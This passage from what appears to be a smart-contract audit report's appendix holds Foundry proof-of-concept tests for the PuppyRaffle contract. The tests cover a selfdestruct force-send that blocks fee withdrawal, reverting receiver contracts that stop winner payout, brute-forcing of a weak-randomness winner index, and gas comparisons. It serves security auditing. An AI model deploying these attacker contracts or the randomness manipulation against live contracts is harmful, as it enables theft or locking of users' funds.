    PuppyRaffle target;

    constructor(PuppyRaffle _target) {
        target = _target;
    }

    receive() external payable {}

    function attack() external {
        selfdestruct(payable(address(target)));
    }
}

contract TestSelfDestructAttack is Test {
    PuppyRaffle puppyRaffle;
    uint256 entranceFee = 1e18;
    address player1 = address(1);
    address player2 = address(2);
    address player3 = address(3);
    address player4 = address(4);
    address feeAddress = address(99);
    uint256 duration = 1 days;

    Attacker attacker;

    function setUp() public {
        puppyRaffle = new PuppyRaffle(
            entranceFee,
            feeAddress,
            duration
        );

        attacker = new Attacker(puppyRaffle);
    }

    function test_self_destruct_attack() public {
        // Setup contract with some fees to collect
        address[] memory players = new address[](4);
        players[0] = player1;
        players[1] = player2;
        players[2] = player3;
        players[3] = player4;
        puppyRaffle.enterRaffle{ value: entranceFee * 4 }(players);

        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);
        puppyRaffle.selectWinner();

        assertEq(uint256(puppyRaffle.totalFees()), 0.8 ether);

        // Fund attacker contract
        (bool success, ) = address(attacker).call{ value: 1 ether }("");
        assertTrue(success);

        // Call attack function
        attacker.attack();

        // Verify raffle contract's balance is larger than totalFees & withdraw fails
        assertEq(address(puppyRaffle).balance, 1.8 ether);
        vm.expectRevert("PuppyRaffle: There are currently players active!");
        puppyRaffle.withdrawFees();
    }
}
```

## A.8 Test File — `test/TestSmartContractRevert.t.sol`

```solidity
// SPDX-License-Identifier: MIT

pragma solidity ^0.7.6;
pragma experimental ABIEncoderV2;

import {Test, console2} from "forge-std/Test.sol";
import {PuppyRaffle} from "../src/PuppyRaffle.sol";

contract Reverter {
    receive() external payable {
        revert("I'm a bad actor");
    }
}

contract TestSmartContractRevert is Test {
    Reverter reverter1 = new Reverter();
    Reverter reverter2 = new Reverter();
    Reverter reverter3 = new Reverter();
    Reverter reverter4 = new Reverter();

    PuppyRaffle puppyRaffle;
    uint256 entranceFee = 1e18;
    address feeAddress = address(99);
    uint256 duration = 1 days;

    function setUp() public {
        puppyRaffle = new PuppyRaffle(
            entranceFee,
            feeAddress,
            duration
        );
    }

    function test_smart_contract_revert() public {
        address[] memory players = new address[](4);
        players[0] = address(reverter1);
        players[1] = address(reverter2);
        players[2] = address(reverter3);
        players[3] = address(reverter4);
        puppyRaffle.enterRaffle{value: entranceFee * 4}(players);

        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);
        vm.expectRevert("PuppyRaffle: Failed to send prize pool to winner");
        puppyRaffle.selectWinner();
    }
}
```

## A.9 Test File — `test/TestZeroAddressIssue.t.sol`

```solidity
// SPDX-License-Identifier: MIT

pragma solidity ^0.7.6;
pragma experimental ABIEncoderV2;

import {Test, console2} from "forge-std/Test.sol";
import {PuppyRaffle} from "../src/PuppyRaffle.sol";
import {ReentrantAttacker} from "../src/ReentrantAttacker.sol";

contract TestZeroAddressIssue is Test {
    PuppyRaffle puppyRaffle;
    uint256 entranceFee = 1e18;
    address feeAddress = address(99);
    uint256 duration = 1 days;

    function setUp() public {
        puppyRaffle = new PuppyRaffle(
            entranceFee,
            feeAddress,
            duration
        );
    }

    function test_zero_address_winner_fails() public {
        // Setup raffle with 5 players
        address[] memory players = new address[](5);
        players[0] = address(1);
        players[1] = address(2);
        players[2] = address(3);
        players[3] = address(4);
        players[4] = address(5);
        puppyRaffle.enterRaffle{ value: entranceFee * 5 }(players);

        // Refund first player
        vm.prank(players[0]);
        puppyRaffle.refund(0);
        assertEq(puppyRaffle.players(0), address(0));

        // Forward time past raffle duration
        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);

        // Manipulate winner to be the refunded player
        uint256 winnerIndex = 1;
        uint256 addressNum;
        for(uint256 i = 0; winnerIndex != 0; i++) {
            winnerIndex = uint256(keccak256(abi.encodePacked(address(i), block.timestamp, block.difficulty))) % players.length;
            addressNum = i;
        }

        console2.log('winning index: ', winnerIndex);
        vm.prank(address(addressNum));
        vm.expectRevert("ERC721: mint to the zero address");
        puppyRaffle.selectWinner();
    }
}
```

## A.10 Test File — `test/TestZeroReturn.t.sol`

```solidity
// SPDX-License-Identifier: MIT

pragma solidity ^0.7.6;
pragma experimental ABIEncoderV2;

import {Test, console} from "forge-std/Test.sol";
import {PuppyRaffle} from "../src/PuppyRaffle.sol";

contract TestZeroReturn is Test {
    PuppyRaffle puppyRaffle;
    uint256 entranceFee = 1e18;
    address player1 = address(1);
    address feeAddress = address(99);
    uint256 duration = 1 days;

    function setUp() public {
        puppyRaffle = new PuppyRaffle(
            entranceFee,
            feeAddress,
            duration
        );
    }

    function test_zero_return() public {
        // Call for index with inactive player
        uint256 inactiveIndex = puppyRaffle.getActivePlayerIndex(player1);

        // Enter player in raffle as first player and call for index again
        address[] memory players = new address[](1);
        players[0] = player1;
        puppyRaffle.enterRaffle{value: entranceFee}(players);
        uint256 activeIndex = puppyRaffle.getActivePlayerIndex(player1);

        // Verify both indexes are 0
        assertEq(inactiveIndex, activeIndex);
    }
}
```

## A.11 Test File — `test/TestGasCosts.t.sol`

```solidity
// SPDX-License-Identifier: MIT

pragma solidity ^0.7.6;
pragma experimental ABIEncoderV2;

import {Test, console2} from "forge-std/Test.sol";

contract GasTester {
    uint256 public s_raffleDuration = 1 days;
    uint256 public immutable i_raffleDuration = 1 days;

    function publicFunction() public {}
    function externalFunction() external {}
}

contract TestGasCosts is Test {
    GasTester gasTester = new GasTester();

    function test_gas_costs() public {
        // Get gas costs of storage variable
        uint256 gasBefore = gasleft();
        uint256 newStorageDuration = gasTester.s_raffleDuration();
        uint256 gasAfter = gasleft();
        uint256 gasUsedStorage = gasBefore - gasAfter;
        console2.log('Gas used for storage', gasUsedStorage);

        // Get gas costs of immutable variable
        gasBefore = gasleft();
        uint256 newImmutableDuration = gasTester.i_raffleDuration();
        gasAfter = gasleft();
        uint256 gasUsedImmutable = gasBefore - gasAfter;
        console2.log('Gas used for immutable', gasUsedImmutable);

        // Test gas cost of cached variable
        gasBefore = gasleft();
        uint256 durationFromCache = newStorageDuration;
        gasAfter = gasleft();
        uint256 gasUsedCache = gasBefore - gasAfter;
        console2.log('Gas used for cache', gasUsedCache);

        assertGt(gasUsedStorage, gasUsedImmutable);
        assertGt(gasUsedStorage, gasUsedCache);
        assertGt(gasUsedImmutable, gasUsedCache);
    }

    // Added for G-4
    function test_function_gas_costs() public {
        uint256 gasBefore = gasleft();
        gasTester.publicFunction();
        uint256 gasAfter = gasleft();
        uint256 gasUsedPublic = gasBefore - gasAfter;
        console2.log('Gas used for public function call', gasUsedPublic);

        // Get gas costs of immutable variable
        gasBefore = gasleft();
        gasTester.externalFunction();
        gasAfter = gasleft();
        uint256 gasUsedExternal = gasBefore - gasAfter;
        console2.log('Gas used for external function', gasUsedExternal);

        assertLt(gasUsedExternal, gasUsedPublic);
    }
}
```
